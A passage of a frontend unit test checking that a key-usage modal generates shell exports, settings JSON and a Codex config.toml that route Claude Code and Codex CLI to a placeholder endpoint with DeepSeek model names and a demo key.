    expect(unixExport).toContain('export ANTHROPIC_AUTH_TOKEN="demo-ds-key"')
    expect(unixExport).toContain('export ANTHROPIC_MODEL="deepseek-flash[1m]"')
    expect(unixExport).toContain('export ANTHROPIC_DEFAULT_OPUS_MODEL="deepseek-flash[1m]"')
    expect(unixExport).toContain('export ANTHROPIC_DEFAULT_SONNET_MODEL="deepseek-flash[1m]"')
    expect(unixExport).toContain('export ANTHROPIC_DEFAULT_HAIKU_MODEL="deepseek-flash[1m]"')
    expect(unixExport).toContain('export CLAUDE_CODE_SUBAGENT_MODEL="deepseek-flash[1m]"')
    expect(unixExport).toContain('export CLAUDE_CODE_EFFORT_LEVEL="max"')
    expect(unixExport).toContain('export CLAUDE_CODE_AUTO_COMPACT_WINDOW="786432"')
    const settingsJson = JSON.parse(claudeBlocks.find((c) => c.includes('"$schema"'))!)
    expect(settingsJson.env.ANTHROPIC_BASE_URL).toBe('https://example.com/anthropic')
    expect(settingsJson.env.ANTHROPIC_MODEL).toBe('deepseek-flash[1m]')
    expect(settingsJson.env.CLAUDE_CODE_EFFORT_LEVEL).toBe('max')
    expect(settingsJson.env.CLAUDE_CODE_AUTO_COMPACT_WINDOW).toBe('786432')

    // Switch to Codex tab: default deepseek-flash + Codex 1.7.0 config.toml fields without standalone_web_search.
    const codexTab = wrapper.findAll('button').find((b) => b.text().includes('keys.useKeyModal.cliTabs.codexCli'))!
    await codexTab.trigger('click')
    await nextTick()
    const codexToml = wrapper.findAll('pre code').map((c) => c.text()).find((c) => c.includes('wire_api = "responses"'))!
    expect(codexToml).toContain('model = "deepseek-flash"')
    expect(codexToml).toContain('review_model = "deepseek-flash"')
    expect(codexToml).not.toContain('model = "deepseek-v4-pro"')
    expect(codexToml).toContain('preferred_auth_method = "apikey"')
    expect(codexToml).toContain('forced_login_method = "api"')
    expect(codexToml).toContain('model_reasoning_effort = "high"')
    expect(codexToml).toContain('show_raw_agent_reasoning = true')
    expect(codexToml).toContain('suppress_unstable_features_warning = true')
    expect(codexToml).toContain('[desktop]\nenabled-reasoning-efforts = ["low", "medium", "high", "xhigh", "ultra", "max"]')
    expect(codexToml).not.toContain('standalone_web_search')
    wrapper.unmount()
  })
})
